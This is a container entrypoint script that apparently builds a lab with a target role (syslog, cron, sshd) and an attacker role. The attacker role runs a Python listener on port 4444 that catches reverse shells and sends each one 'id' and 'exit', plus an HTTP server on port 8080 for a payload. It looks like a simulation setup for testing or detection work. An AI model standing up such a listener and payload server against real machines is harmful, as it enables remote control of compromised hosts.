#!/bin/sh
# role=target: syslog + cron + sshd.
# role=attacker: a C2 listener on 4444 (each reverse shell receives "id", then "exit", then is closed)
#                + a web server for the payload on 8080.
if [ "$ROLE" = "attacker" ]; then
  python3 -u -c '
import socket, threading, time
s = socket.socket(); s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind(("0.0.0.0", 4444)); s.listen(64)
def op(c):
    try:
        time.sleep(0.8); c.sendall(b"id\nexit\n"); time.sleep(0.6)
    except OSError:
        pass
    c.close()
while True:
    c, a = s.accept(); print("shell from", a[0], flush=True)
    threading.Thread(target=op, args=(c,), daemon=True).start()
' &
  cd /srv/www && exec python3 -m http.server 8080
fi
rsyslogd
cron
exec /usr/sbin/sshd -D -e
